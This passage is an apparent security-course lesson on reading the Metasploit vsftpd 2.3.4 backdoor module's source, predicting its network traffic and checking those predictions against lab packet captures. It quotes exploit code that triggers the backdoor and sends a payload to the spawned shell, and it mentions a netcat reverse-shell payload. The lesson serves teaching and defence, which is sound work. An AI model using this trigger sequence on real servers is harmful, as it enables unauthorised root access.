# Lesson 22.12: Reading a module's source

Module 22: Authorized security testing · about 95 minutes · status: reviewed · facts checked 2026-12-06

## Why this matters

[Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4) gave you a rule before you had ever run Metasploit: for any module you are about to use, record the files it may create, the processes it may start and what cleanup it needs, and resolve anything unclear before execution. The lessons from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) to [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9) then ran the vsftpd backdoor module three times and learned what it did mostly by watching. The module's own metadata wasn't much help: its notes give its reliability, its stability and its side effects all as unknown.

The module itself is a text file. Every connection it opens, every byte it sends and every message it prints is written in it, in about two hundred lines of Ruby. Reading that file before a run turns "let's see what happens" into a list of predictions you can check, and a defender can do the same reading to know what a tool will leave behind before anyone points it at their network. In this lesson you read the module the course already ran, write down what it should put on the wire, and test every line of that against the capture [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) recorded and the one [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9) read. You write no module and run no attack. You also find out what the file can't tell you, and where that knowledge lives instead.

## Before you start

- Recall the review a proposed module needs before it runs, and the check codes Appears and Vulnerable, from [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4).
- Recall the vsftpd module's check, its run with `cmd/unix/reverse_netcat`, the capture `msf-run.pcap` and how to rebuild it from text, from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).
- Recall the module's default payload, which fetches a program from Kali and runs it, from [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8).
- Recall the capture `mtr-run.pcap` of that run and how to rebuild it, from [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9).
- Recall the evidence of the December 5 runs and the seven seconds between the target's callback and the console's session line, from [Running an authorized test end to end](22-11_running-an-authorized-test-end-to-end.md) (Lesson 22.11).
- Recall `tshark -r`, display filters and following a TCP stream from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6).

Everything in this lesson runs in your WSL2 Ubuntu 24.04 terminal as an ordinary user. Nothing needs sudo or the lab VMs, and nothing is run against any machine. The first block downloads two text files from GitHub; every other block works offline. You need the two captures: `~/m22lab/msf/msf-run.pcap` from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) and `~/m22lab/mtr/mtr-run.pcap` from [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9). If either is missing, run the block in that lesson that rebuilds it from text.

The course ran every block on December 6, 2026, in WSL2 Ubuntu 24.04 from a fresh home folder, with curl 8.5.0, TShark 4.2.2 and GNU grep 3.11. Ruby isn't needed: you read the source, you don't run it.

## What you'll be able to do

- Get a module's source pinned to the release you ran, prove it with a hash, and read the license it is under.
- Find in the source every connection a module opens, every byte it sends and every message it prints.
- Turn that reading into a prediction table written before you look at any evidence.
- Test each prediction against a capture and the console output, and name what the source can't tell you.

## The source you can trust

### The problem

The course's Kali has Metasploit Framework 6.4.135. The newest version of the module in the framework's public repository is not necessarily that one. If you read whatever version is newest today, you may be reading code that never ran on December 5, and a prediction from it proves nothing about that run.

### A pinned version, a hash and a license

The repository has a tag for the release, `6.4.135`, and a URL that names the tag returns the file as it was in that release, whatever has changed since. That is a **pinned version**: a copy tied to one named release, so that what you read is what ran. The installed framework on Kali holds its own copy; the course read the public copy at the tag instead, so that no lab machine had to be started. If you have the lab, hashing Kali's copy and comparing it with the hash below would close that last gap.

The hash matters for the same reason it did for the captures. It lets anyone who reads this lesson later prove that their copy is the same bytes. The two hashes the block prints are the ones the course got on December 6, 2026.

The license matters because this lesson prints parts of the file. The framework's `LICENSE` file opens with a stanza that covers every file, `Files: *`, under the 3-clause BSD license, and then lists third-party files that are under other licenses. The block counts the license lines that name this module or its folder: none do. The module also declares its own license on line 29. The 3-clause BSD license allows the source to be redistributed, with or without changes, as long as the copyright notice, the list of conditions and the disclaimer go with it. They are printed under Sources at the end of this lesson, and they cover every line of the module this lesson prints.

### How a module file is laid out

The file is a class named `MetasploitModule` holding a few kinds of method. In Ruby's own words, a method definition is the `def` keyword, a method name, the body and the `end` keyword:

- **`initialize`** holds the metadata you have already seen through `info`: the name, the references, the default payload, the options. Two items matter for prediction. `'Space' => 2000` is the most bytes the payload may take. `register_options([ Opt::RPORT(21) ])` is why `RPORT` was already 21.
- **`check`** is what `check` runs, and also what the automatic check runs at the start of `run`. The module says so near its top: it adds `Msf::Exploit::Remote::AutoCheck` with a `prepend` line. That file, in the same release, prints `Running automatic check ("set AutoCheck false" to disable)`, calls `check`, and prints the check's message when the answer is Appears or Vulnerable.
- **`exploit`** is what `run` does after the check.
- **Helper methods**, here `get_banner` and `handle_backdoor`, are pieces the other methods call.

Some Ruby is enough to read it. Text in double quotes with `#{...}` inside has the value of what is inside the braces put in its place, so `"USER #{ftp_user}\r\n"` is the word USER, a space, whatever `ftp_user` holds, then the two line-ending characters FTP uses; text in single quotes is taken as written. A line whose first non-blank character is `#` is a comment, which runs to the end of the line: Ruby skips it, and you should read it, because the authors explain themselves there. `if` and `unless` run the lines below them, down to `end`, when their test is true and false respectively.

### Worked example: get the source and prove it

Open your WSL2 Ubuntu terminal.

**Linux**

```bash
# Make this lesson's folder in your lab guest and work in it
mkdir -p ~/m22lab/src && cd ~/m22lab/src
# Download the module's source as it was in framework release 6.4.135: stop on an HTTP error (-f), no progress bar (-s) but show errors (-S)
curl -fsS -o vsftpd_234_backdoor.rb https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.135/modules/exploits/unix/ftp/vsftpd_234_backdoor.rb
# Download the framework's license file from the same release
curl -fsS -o LICENSE https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.135/LICENSE
# Print both files' SHA-256 to compare with the values below
sha256sum vsftpd_234_backdoor.rb LICENSE
# Show the license stanza that covers every file not listed as an exception
sed -n '4,6p' LICENSE
# Count the license lines that name this module or its folder: 0 means it is not an exception
grep -c -e vsftpd -e 'unix/ftp' LICENSE || true
# Show the license line the module itself declares
grep -n "'License'" vsftpd_234_backdoor.rb
# Count the module's lines
wc -l < vsftpd_234_backdoor.rb
# List the module's methods with their line numbers
grep -n '^ *def ' vsftpd_234_backdoor.rb
```

```text
b1e32c513fe544b9398687b89919a6052f5cb2417768327e16c47245faad9e40  vsftpd_234_backdoor.rb
b0567d8639fa81ff23400edbc4667905d5f7145b519e38317746e227eee847b4  LICENSE
Files: *
Copyright: 2006-2026, Rapid7, Inc.
License: BSD-3-clause
0
29:        'License' => MSF_LICENSE,
217
13:  def initialize(info = {})
69:  def get_banner
85:  def check
126:  def exploit
192:  def handle_backdoor(s)
```

The module's hash must be `b1e32c513fe544b9398687b89919a6052f5cb2417768327e16c47245faad9e40` and the license file's `b0567d8639fa81ff23400edbc4667905d5f7145b519e38317746e227eee847b4`. If either differs, you have a different file, and none of the line numbers below will match.

The license stanza says what you expected: Rapid7's copyright and the 3-clause BSD license for every file, and the count of lines naming this module or its folder in the exception list is `0`. The module's line 29 declares `MSF_LICENSE`, the framework's own.

The file is 217 lines and has five methods: `initialize` at line 13, `get_banner` at 69, `check` at 85, `exploit` at 126 and `handle_backdoor` at 192. Two hundred lines is short enough to read whole, and you should, once. The next section shows how to find the lines that matter without reading every one.

### Check your understanding

1. Why does the download name `6.4.135` in its URL instead of reading the newest version?
2. The module's notes give its side effects as unknown. Why is the source still a better guide than those notes?
3. Which method runs when the console prints `Running automatic check`, and how does the module make that happen?

## What the source says it will send

### The problem

You want a list of everything the module puts on the wire, in order, before you see any capture. Reading top to bottom gives you the order but hides the network calls among the messages. Searching for the few names that touch the network gives you every call, out of order. Do both.

### Four names to search for

Four names cover everything this module does to the network:

- **`connect`** opens a TCP connection. The framework's file for TCP modules, in the same release, defines it as `connect(global = true, opts={})`: it connects to `RHOST` and `RPORT` unless `opts` names another port, and when the first argument is `false` the new connection is not made the module's main one, `sock`. So `self.connect(false, { 'RPORT' => 6200 })` is a side connection to port 6200, and a plain `connect` is the main connection to port 21.
- **`put`** sends bytes on a connection: `sock.put` on the main one, `s.put` on the one passed to `handle_backdoor`.
- **`get_once`** waits for a reply. In the framework's input and output library that the release uses, rex-core 0.1.36, `get_once(length, timeout)` waits up to `timeout` seconds for data and returns what one read brings, or nothing if no data came. A line that sends and is followed by no `get_once` doesn't wait for an answer.
- **`rand_text_alphanumeric`** makes up text. In rex-text 0.2.63, the version the release uses, it picks from A to Z, a to z and 0 to 9. Its length here is `rand(6) + 1`, and Ruby's documentation says `rand(6)` returns an integer from 0 up to, but not including, 6. So every made-up name is 1 to 6 letters or digits.

Two more lines in each connection call carry meaning. Each of the three side connections to port 6200 ends in `rescue nil`: if the connection fails, the module carries on with an empty `nsock` instead of stopping, and the next line, `if nsock`, decides what to do. The comment above the first one says why it tries at all: "Check for backdoor first, else exploit will fail".

Messages come in two kinds. The framework's file for them defines each `vprint_` method as the matching `print_` method that prints only when the `VERBOSE` setting is on, which makes its text a **verbose message**. [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) never turned it on. That splits the module's messages into the ones a default run prints and the ones it keeps to itself, which you will test at the end of this lesson.

![Read the source, predict, then test: four names in the module (connect, put, get_once, rand_text_alphanumeric) feed a prediction table written before looking at any evidence, and a tshark and awk test for each row prints HOLDS or FAILS with the evidence.](assets/22-12-predict-then-test.svg)

### Worked example: find every call

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Every line that opens a connection, and to which port
grep -n -E '\bconnect\b|RPORT' vsftpd_234_backdoor.rb
# Every line that writes to a connection (put)
grep -n 'put(' vsftpd_234_backdoor.rb
# Every value it makes up at random, and every wait for a reply (get_once)
grep -n -E 'rand_text|get_once' vsftpd_234_backdoor.rb
# The payload's size limit
grep -n "'Space'" vsftpd_234_backdoor.rb
# Print the lines of exploit that send the user name, then the password, then connect to the backdoor
sed -n '155,158p;173,183p' vsftpd_234_backdoor.rb
# Print handle_backdoor, the method that runs once the backdoor answers
sed -n '192,216p' vsftpd_234_backdoor.rb
```

```text
66:    register_options([ Opt::RPORT(21) ])
88:    nsock = self.connect(false, { 'RPORT' => 6200 }) rescue nil
95:    connect
135:    nsock = self.connect(false, { 'RPORT' => 6200 }) rescue nil
147:    # Now connect to the FTP service
149:    connect
179:    nsock = self.connect(false, { 'RPORT' => 6200 }) rescue nil
185:      print_warning("Unable to connect to backdoor on 6200/TCP. Cooldown?")
202:      raise Msf::Exploit::Failed, 'Could not connect to backdoor'
108:    sock.put("USER #{ftp_user}\r\n")
157:    sock.put("USER #{ftp_user}\r\n")
175:    sock.put("PASS #{ftp_pass}\r\n")
194:    s.put("id\n")
212:      s.put(c)
70:    banner = sock.get_once(-1, 30).to_s
106:    ftp_user = rand_text_alphanumeric(rand(6) + 1)
109:    resp = sock.get_once(-1, 30).to_s
155:    ftp_user = "#{rand_text_alphanumeric(rand(6) + 1)}:)"
158:    resp = sock.get_once(-1, 30).to_s
173:    ftp_pass = "#{rand_text_alphanumeric(rand(6) + 1)}"
197:    r = s.get_once(-1, 5).to_s
40:          'Space' => 2000,
    ftp_user = "#{rand_text_alphanumeric(rand(6) + 1)}:)"
    vprint_status("Trying to log into FTP via backdoor. User: #{ftp_user}")
    sock.put("USER #{ftp_user}\r\n")
    resp = sock.get_once(-1, 30).to_s
    ftp_pass = "#{rand_text_alphanumeric(rand(6) + 1)}"
    vprint_status("Trying to log into FTP via backdoor. Password: #{ftp_pass}")
    sock.put("PASS #{ftp_pass}\r\n")

    # Do not bother reading the response from password, just try the backdoor
    vprint_status("Connecting to backdoor on 6200/TCP")
    nsock = self.connect(false, { 'RPORT' => 6200 }) rescue nil
    if nsock
      print_good("Backdoor has been spawned!")
      handle_backdoor(nsock)
      return
  def handle_backdoor(s)
    vprint_status("Trying 'id' command")
    s.put("id\n")

    # Wait 5 seconds and get everything
    r = s.get_once(-1, 5).to_s
    if r !~ /uid=/
      print_error("The service on port 6200/TCP does not appear to be a fresh shell. Already exploited?")
      # Finished with the backdoor
      disconnect(s)
      raise Msf::Exploit::Failed, 'Could not connect to backdoor'
    end

    vprint_good("UID: #{r.strip}")

    unless payload.encoded.empty?
      c = ""
      c << payload.encoded
      c << "\n"
      vprint_status("Running: #{c.strip}")
      s.put(c)
    end

    handler(s)
  end
```

The first search found nine lines. Five of them open connections: line 88 in `check` and line 135 in `exploit` try port 6200, line 95 and line 149 connect to the FTP port, and line 179 tries port 6200 a second time in `exploit`. The other four don't: line 66 sets the default port, and lines 147, 185 and 202 contain the word in a comment, a message and an error. That is what a plain text search does: read each hit before you count it.

The second search found five sends: `USER` at line 108 in `check`; `USER` and `PASS` at lines 157 and 175 in `exploit`; `id` and a newline at line 194; and `c` at line 212, which is the payload. The third search shows three random values, the check's user name at line 106 and the exploit's user name and password at 155 and 173, and four waits: the banner at line 70, the replies to the two `USER` lines at 109 and 158, and the reply to `id` at 197 with a five-second limit. Nothing waits after `PASS` at line 175. The comment two lines below it says so outright: "Do not bother reading the response from password, just try the backdoor".

The first excerpt shows the user name the exploit makes, `rand_text_alphanumeric(rand(6) + 1)` with `:)` added, the smiley the backdoor looks for. The second is the whole of `handle_backdoor`: send `id`, wait up to five seconds, give up unless the answer contains `uid=`, then send the payload with a newline after it, and finally call `handler(s)`.

### A prediction table, written first

A **prediction table** lists, one row each, what you expect a capture or a log to show, with the source lines each row comes from, written down before you look. Writing it first is the whole point. A prediction written after you have seen the evidence is a description, and it will fit whatever you saw.

Each row should be testable by a program, not by your judgment, so it names counts, sizes and patterns. It should also say which lines it comes from, so that if a row fails you know which part of your reading was wrong.

### Worked example: write the predictions

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Write predictions.txt: what the source says each check and run puts on the wire, one row each, written BEFORE looking at any capture
cat > predictions.txt <<'EOF'
ID|Source lines|Prediction
P1|88-95, 135-149|Every FTP connection is opened right after a connection attempt to port 6200
P2|88, 135, 179|Port 6200 refuses every attempt made before the smiley login's PASS
P3|106-108|A check sends USER with 1 to 6 random letters or digits, no smiley, and never PASS
P4|155-157, 173-175|The run sends USER with 1 to 6 letters or digits plus :) and then PASS with 1 to 6
P5|175-179|After PASS the run connects to 6200 without waiting for the FTP server's reply
P6|194|The first bytes sent on the open 6200 connection are id and a newline: 3 bytes
P7|210-212|The next bytes sent there are the payload command and a newline, at most 2000 bytes
P8|108, 157, 175|USER and PASS are the only FTP commands the module ever sends
EOF
# Print the table with its columns lined up (-t), splitting on the bar (-s)
column -t -s '|' predictions.txt
```

```text
ID  Source lines      Prediction
P1  88-95, 135-149    Every FTP connection is opened right after a connection attempt to port 6200
P2  88, 135, 179      Port 6200 refuses every attempt made before the smiley login's PASS
P3  106-108           A check sends USER with 1 to 6 random letters or digits, no smiley, and never PASS
P4  155-157, 173-175  The run sends USER with 1 to 6 letters or digits plus :) and then PASS with 1 to 6
P5  175-179           After PASS the run connects to 6200 without waiting for the FTP server's reply
P6  194               The first bytes sent on the open 6200 connection are id and a newline: 3 bytes
P7  210-212           The next bytes sent there are the payload command and a newline, at most 2000 bytes
P8  108, 157, 175     USER and PASS are the only FTP commands the module ever sends
```

Read each row against the source. P1 and P2 come from the knocks on port 6200 that come before both FTP connections, and from `rescue nil`, which only makes sense if the authors expected that knock to fail on a target that hasn't been triggered. P3 and P4 come from the random names. P5 comes from the missing `get_once` after `PASS`. P6 and P7 come from `handle_backdoor`, and P7's limit from `'Space' => 2000`. P8 comes from the absence of any other `put` on the FTP connection: the module never sends `QUIT`, it just closes.

Notice what isn't in the table. Nothing in this file writes to the target's disk, starts a process there, or opens a port there by itself. Those all happen on the target, through the backdoor and the payload, and this file only sends them text.

### Check your understanding

4. Which line shows that the module doesn't wait for the server's answer to `PASS`, and what should the capture show because of it?
5. Why does a plain search for `connect` find nine lines when only five of them open a connection?
6. What makes a prediction written after seeing the capture worthless as a test?

## Testing the prediction against the evidence

### The problem

You have eight rows written from the source and a capture that was recorded long before you read it. The capture can't have been shaped by your reading, which is what makes it a fair test. What you need now is a test for each row that prints its evidence, so that a reader can check your verdict as well as the program's.

### A test for each row

The script below uses only `tshark` and `awk`. For each row it pulls out the packets the row talks about and prints HOLDS or FAILS with the evidence after it. The display filters are the ones you know from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6): `tcp.flags.syn==1 && tcp.flags.ack==0` is a connection opening, a packet from port 6200 with the reset flag is a refusal, and one with both SYN and ACK is an acceptance. Each `awk` line is short: read the fields, compare, count.

### Worked example: test the predictions on the Metasploit capture

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Write test.sh: test predictions P1 to P8 against one capture and print the evidence for each
cat > test.sh <<'EOF'
#!/bin/bash
# usage: bash test.sh CAPTURE    (Kali is 10.66.6.101, the target 10.66.6.100)
c=$1
t() { tshark -r "$c" "$@" 2>/dev/null; }
# Kali's connection openings to 6200 and 21, in order: frame number and port
opens=$(t -Y 'ip.src==10.66.6.101 && tcp.flags.syn==1 && tcp.flags.ack==0 && (tcp.dstport==6200 || tcp.dstport==21)' -T fields -e frame.number -e tcp.dstport)
# The FTP commands Kali sent: frame, stream, command, argument
cmds=$(t -Y 'ftp.request.command' -T fields -e frame.number -e tcp.stream -e ftp.request.command -e ftp.request.arg)
passf=$(awk '$3=="PASS" {print $1; exit}' <<<"$cmds")
passs=$(awk '$3=="PASS" {print $2; exit}' <<<"$cmds")
# P1: every 21 directly follows a 6200
seq=$(awk '{printf "%s ", $2}' <<<"$opens")
bad=$(awk 'prev!="6200" && $2=="21" {n++} {prev=$2} END {print n+0}' <<<"$opens")
echo "P1 $( [ "$bad" = 0 ] && echo HOLDS || echo FAILS ): opening order $seq"
# P2: the target's answer to each 6200 attempt: R for a reset, A for an accept (SYN and ACK)
ans=$(t -Y 'tcp.srcport==6200 && (tcp.flags.reset==1 || (tcp.flags.syn==1 && tcp.flags.ack==1))' -T fields -e frame.number -e tcp.flags.reset)
before=$(awk -v p="$passf" '$1<p {printf "%s", ($2=="1"||$2=="True")?"R":"A"}' <<<"$ans")
after=$(awk -v p="$passf" '$1>p {printf "%s", ($2=="1"||$2=="True")?"R":"A"}' <<<"$ans")
echo "P2 $( [[ "$before" =~ ^R+$ ]] && echo HOLDS || echo FAILS ): before PASS $before, after PASS $after"
# P3: users without a smiley, each 1 to 6 letters or digits, in a stream with no PASS
plain=$(awk '$3=="USER" && $4 !~ /:\)$/ {print $2, $4}' <<<"$cmds")
okp=$(awk -v s="$passs" '$2 ~ /^[A-Za-z0-9]{1,6}$/ && $1!=s {n++} END {print n+0}' <<<"$plain")
echo "P3 $( [ "$okp" = "$(grep -c . <<<"$plain")" ] && echo HOLDS || echo FAILS ): plain users $(awk '{printf "%s ", $2}' <<<"$plain")"
# P4: the smiley user and the password, in the same stream
smile=$(awk '$3=="USER" && $4 ~ /:\)$/ {print $2, $4}' <<<"$cmds")
pw=$(awk '$3=="PASS" {print $4}' <<<"$cmds")
ok4=$(awk -v s="$passs" -v pw="$pw" '$1==s && $2 ~ /^[A-Za-z0-9]{1,6}:\)$/ && pw ~ /^[A-Za-z0-9]{1,6}$/ {n++} END {print n+0}' <<<"$smile")
echo "P4 $( [ "$ok4" = 1 ] && echo HOLDS || echo FAILS ): USER $(awk '{print $2}' <<<"$smile") then PASS $pw in stream $passs"
# P5: time from PASS to the next 6200 attempt, and to the server's first reply after PASS on the FTP connection
tp=$(t -Y "frame.number==$passf" -T fields -e frame.time_relative)
ts=$(awk -v p="$passf" '$1>p && $2=="6200" {print $1; exit}' <<<"$opens")
tsyn=$(t -Y "frame.number==$ts" -T fields -e frame.time_relative)
trep=$(t -Y "tcp.stream==$passs && frame.number>$passf && ip.src==10.66.6.100 && tcp.len>0" -T fields -e frame.time_relative | head -n 1)
echo "P5 $( awk -v a="$tsyn" -v b="$trep" 'BEGIN {exit !(b=="" || a<b)}' && echo HOLDS || echo FAILS ): 6200 attempt $(awk -v a="$tsyn" -v p="$tp" 'BEGIN {printf "%.4f", a-p}') s after PASS; server reply $( [ -n "$trep" ] && awk -v a="$trep" -v p="$tp" 'BEGIN {printf "%.4f s after PASS", a-p}' || echo none )"
# P6 and P7: what Kali sent on the accepted 6200 connection, in order: size and the last byte in hex
st=$(t -Y "frame.number==$ts" -T fields -e tcp.stream)
sent=$(t -Y "tcp.stream==$st && ip.src==10.66.6.101 && tcp.len>0" -T fields -e tcp.len -e tcp.payload)
first=$(sed -n 1p <<<"$sent"); second=$(sed -n 2p <<<"$sent")
echo "P6 $( [ "$(cut -f2 <<<"$first")" = 69640a ] && echo HOLDS || echo FAILS ): first $(cut -f1 <<<"$first") bytes, hex $(cut -f2 <<<"$first")"
n7=$(cut -f1 <<<"$second"); h7=$(cut -f2 <<<"$second")
echo "P7 $( [ -n "$n7" ] && [ "$n7" -le 2000 ] && [ "${h7: -2}" = 0a ] && echo HOLDS || echo FAILS ): next $n7 bytes, last byte ${h7: -2}, stream $st"
# P8: every FTP command Kali sent, counted by name
names=$(awk '{print $3}' <<<"$cmds" | sort | uniq -c | awk '{printf "%s x%s ", $2, $1}')
echo "P8 $( awk '$3!="USER" && $3!="PASS" {n++} END {exit n+0}' <<<"$cmds" && echo HOLDS || echo FAILS ): $names"
EOF
# Run it against Lesson 22.7's capture, the run that used check and then run
bash test.sh ~/m22lab/msf/msf-run.pcap
# Print stream 5 as text: the smiley login, and the one reply the module never read
tshark -r ~/m22lab/msf/msf-run.pcap -q -z follow,tcp,ascii,5
```

```text
P1 HOLDS: opening order 6200 21 6200 21 6200 21 6200
P2 HOLDS: before PASS RRR, after PASS A
P3 HOLDS: plain users 58yv T8NP
P4 HOLDS: USER W2R:) then PASS ED8lsM in stream 5
P5 HOLDS: 6200 attempt 0.0018 s after PASS; server reply 26.8007 s after PASS
P6 HOLDS: first 3 bytes, hex 69640a
P7 HOLDS: next 94 bytes, last byte 0a, stream 6
P8 HOLDS: PASS x1 USER x3

===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 5
Node 0: 10.66.6.101:37385
Node 1: 10.66.6.100:21
	20
220 (vsFTPd 2.3.4)

12
USER W2R:)

	34
331 Please specify the password.

13
PASS ED8lsM

	10
500 OOPS:
	20
priv_sock_get_result
===================================================================
```

All eight rows hold. Read the evidence, not only the verdicts.

- **P1:** the openings to port 6200 and port 21 alternate, `6200 21 6200 21 6200 21 6200`: three knocks, each followed by an FTP connection (the script's `check`, the automatic check, the exploit), then the exploit's second try at port 6200.
- **P2:** the three knocks before the password were refused, `RRR`, and the one after it was accepted, `A`. The backdoor's port opened between the two.
- **P3 and P4:** the checks logged in as `58yv` and `T8NP` and never sent a password; the exploit sent `W2R:)` and then `ED8lsM`, all on stream 5. Three, four and six characters, inside the 1 to 6 the source allows.
- **P5:** the exploit tried port 6200 0.0018 seconds after sending the password. The FTP server's only reply after the password came 26.8007 seconds later. The stream printed below the tests shows what it was: `500 OOPS:` and `priv_sock_get_result`, an error from vsftpd, long after the module had stopped listening on that connection. Line 177's comment is borne out: the answer to `PASS` was never needed.
- **P6:** the first bytes on the accepted connection were 3, hex `69640a`: `i`, `d` and a newline.
- **P7:** the next were 94 bytes ending in a newline, well under 2,000. [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) printed that line in full: the `mkfifo` and `nc` command of `cmd/unix/reverse_netcat`.
- **P8:** the only FTP commands were `USER`, three times, and `PASS`, once.

A row that holds is evidence that you read the source correctly for this run. It isn't proof that the module always behaves this way: P1 only holds while nothing is listening on port 6200, as Try it shows.

### What the console should print

The same reading predicts the console. With `VERBOSE` off, only the `print_` messages on the path the run took should appear, and none of the `vprint_` ones. The next block takes the lines [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s run printed from `run -z` to the session, and checks every message the module can print against them. Because most messages end in a value, `#{...}`, the block searches only for the fixed text in front of it.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Write console-22-7.txt: what Lesson 22.7's run printed from run -z to the session, copied from that lesson
cat > console-22-7.txt <<'EOF'
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.66.6.100:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.66.6.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[+] 10.66.6.100:21 - Backdoor has been spawned!
[*] Command shell session 1 opened (10.66.6.101:4444 -> 10.66.6.100:34192) at 2026-12-05 15:54:14 -0500
[*] Session 1 created in the background.
EOF
# For every message the module can print: its kind, whether its fixed text is in the console file, and the text up to the first variable
awk 'NR==FNR {con = con $0 "\n"; next} match($0, /v?print_[a-z]+\("[^"]*/) {s = substr($0, RSTART, RLENGTH); k = s; sub(/\(.*/, "", k); m = s; sub(/^[^"]*"/, "", m); sub(/#\{.*/, "", m); printf "%-15s %-5s %s\n", k, (index(con, m) ? "seen" : "-"), m}' console-22-7.txt vsftpd_234_backdoor.rb
```

```text
vprint_status   -     FTP banner:
vprint_status   -     Checking if backdoor has already been triggered (else exploit will fail)
print_error     -     The port used by the backdoor bind listener is already open/in-use (6200/TCP)
vprint_status   -     Connecting to FTP service
vprint_status   -     Checking FTP banner
print_status    seen  FTP banner hints its vulnerable:
vprint_status   -     FTP banner:
vprint_status   -     Trying to log into FTP (User:
print_error     -     This server is configured for anonymous only and the backdoor code cannot be reached
print_error     -     This server did not respond as expected:
vprint_error    seen  Session
print_warning   -     The port used by the backdoor bind listener is already open. Trying...
vprint_error    -     Someone has beat us to it, the backdoor is already in-use!
vprint_status   -     Connecting to FTP service
vprint_status   -     Checking FTP banner
vprint_status   -     Trying to log into FTP via backdoor. User:
print_error     -     This server is configured for anonymous only and the backdoor code cannot be reached
print_error     -     This server did not respond as expected:
vprint_status   -     Trying to log into FTP via backdoor. Password:
vprint_status   -     Connecting to backdoor on 6200/TCP
print_good      seen  Backdoor has been spawned!
print_warning   -     Unable to connect to backdoor on 6200/TCP. Cooldown?
vprint_status   -     Trying 'id' command
print_error     -     The service on port 6200/TCP does not appear to be a fresh shell. Already exploited?
vprint_good     -     UID:
vprint_status   -     Running:
```

The module can print 26 messages: 10 with `print_` and 16 with `vprint_`. Three are marked `seen`. Two are what the source predicts: the banner line from `check`, printed once here because the automatic check ran it, and `Backdoor has been spawned!` from line 181. None of the error and warning messages appear, because the run never took those branches.

The third `seen` is a false match, and it is the most useful line in the output. `vprint_error("Session #{sid} is already connected to the backdoor")` has only `Session ` before its value, and the console file has `Session 1 created in the background.`, a line that appears nowhere in this module's source. A test that matches on eight characters can't tell those apart. Read every hit, and make fixed text long enough to mean something before you trust a match on it.

The other console lines come from elsewhere too. `Started reverse TCP handler` and the two session lines are not in this file at all: they come from framework code the module calls. `The target appears to be vulnerable.` is the check's answer, printed by the AutoCheck file you met in the first section. Reading one file tells you about that file; the console mixes several.

### What the source can't tell you

Go back to the target's side of [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7). The `ps` output showed `nc 10.66.6.101 4444` running as root, and `netstat` showed a program named `sh` listening on port 6200. None of that is in this file. The listener on port 6200 is the backdoor itself, code inside the altered vsftpd that this module only knocks on; that it runs as root comes from how the target starts vsftpd. The `nc` process and the named pipe in `/tmp` come from the payload, whose text is written in the payload's own module, not here; [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9)'s capture shows a different payload going down the same `s.put(c)` as a `curl` command. So a review that reads only the exploit module can predict the traffic, and still has to read the payload and know the target to predict what is left behind on it.

The same goes for time. [Running an authorized test end to end](22-11_running-an-authorized-test-end-to-end.md) (Lesson 22.11) found that the target's callback reached Kali at 20:54:07 and the console announced the session at 20:54:14 (15:54:14 Kali's time), and called the gap "most likely" the console testing the shell first. This file can't settle that. Once it has sent the payload, the only line left in `handle_backdoor` is `handler(s)`, which hands the connection on. The callback comes after the payload, so the seven seconds are spent in code that this file calls but doesn't contain. The honest answer stays "most likely", and the place to look next is named.

### Check your understanding

7. P2 printed `RRR` before the password and `A` after it. What would a reader conclude if the first letter had been `A`?
8. Why was the `seen` next to `Session ` wrong, and how would you change the test so it couldn't happen?
9. Name two things [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7) found on the target that this module's source can't predict, and say where each one comes from.

## Common mistakes

**Reading the newest source instead of the one you ran.** A module can change between releases. Pin the version the tool reports, and prove your copy with a hash before you build anything on it.

**Trusting the description over the code.** The metadata here says the side effects are unknown and the description talks about the backdoor's history. Only the code says the module knocks on port 6200 before every login. Read the methods.

**Reading only `exploit`.** The check and the automatic check send traffic too: two of this run's three FTP connections came from `check`. Read every method the run will call, including the ones a `prepend` or `include` line adds.

**Writing the prediction after looking.** A table written with the capture open will match the capture. Write it, save it, then test it.

**Trusting a short match.** Eight characters of fixed text matched a line from a different program. Check every match by eye, and treat a match on a short or common string as a question, not an answer.

## Try it

This exercise takes about 30 minutes. Everything runs in WSL2 Ubuntu in `~/m22lab/src`, after the worked examples, which wrote the files the parts use. Nothing needs sudo, the network or the lab VMs. Part 3 is written.

**Part 1: The same predictions, a different run**

Purpose: see which parts of a reading depend on the module and which depend on how it was run.

Do: before you run anything, write down what you expect from [Detecting and removing Meterpreter](22-09_detecting-and-removing-meterpreter.md) (Lesson 22.9)'s capture. That run had no separate `check` line, used the module's default payload, and the capture was cut by connection. Then run the block.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/src
# Run the same tests against Lesson 22.9's capture: a run with no separate check, and the default fetch payload
bash test.sh ~/m22lab/mtr/mtr-run.pcap
```

```text
P1 HOLDS: opening order 6200 21 6200 21 6200
